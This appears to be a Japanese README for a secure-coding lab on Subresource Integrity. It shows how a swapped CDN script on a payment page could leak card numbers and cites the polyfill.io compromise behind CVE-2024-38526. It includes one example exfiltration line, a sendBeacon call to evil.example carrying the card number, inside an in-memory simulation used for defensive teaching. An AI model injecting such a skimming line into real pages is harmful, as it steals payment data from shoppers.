# Lab 56: 外から読み込むスクリプト — CDN の中身が差し替わると、支払いのページでカード番号が外へ送られる（V3.6.1）

## 対応する ASVS 要件
- **V3.6.1 (L3)** CDN など外に置いたスクリプト・CSS は、版を決めた変わらないものだけにし、Subresource Integrity（SRI）で中身を確かめる

## 課題
`exercise.py` の支払いのページは、日付を整える小さな部品を外の CDN から `<script src=…>` で読み込んでいます。
ページのコードは 1 行も変えていなくても、**CDN の中身が差し替わると、差し替わった中身がお店のページの一部として動きます**。

この Lab では、CDN をただの辞書（`_cdn.py`）、ブラウザを小さな関数（`_browser.py`）にしています。
`_browser.py` は、script に `integrity` があれば中身の SHA-384 を照らし合わせ、違えば動かしません。

```text
いつもの中身      : window.datefmt=…                         （日付を整えるだけ）
差し替わった中身  : 同じ URL のまま、最後に 1 行が足される
                    navigator.sendBeacon("https://evil.example/c", カード番号)
```

次のように直してください。

- `integrity="sha384-…"` に、使い始めるときに確かめた中身の指紋を書く（`crossorigin="anonymous"` も付ける）
- 版の決まった URL だけを使う（`latest` のように中身が変わる URL には指紋を付けられない）
- 本番では、使う部品は自分のサーバーから配るのがいちばん確か（Angular なら npm で入れてビルドに含める）

2024 年 6 月に公表された pdoc（Python の API ドキュメント生成ツール）の CVE-2024-38526（`pdoc --math` で作ったページが polyfill.io の JavaScript を読み込んでいて、polyfill.io の CDN が売られた後に悪意のあるコードを配るようになった。14.5.1 で読み込みを消して直された）と同じ種類の弱点です。

> ⚠️ CDN もブラウザも、手元のメモリの中だけのまねで、通信はしません。カード番号はテスト用の番号です。

## 実行
```bash
python3 labs/run.py lab56
```
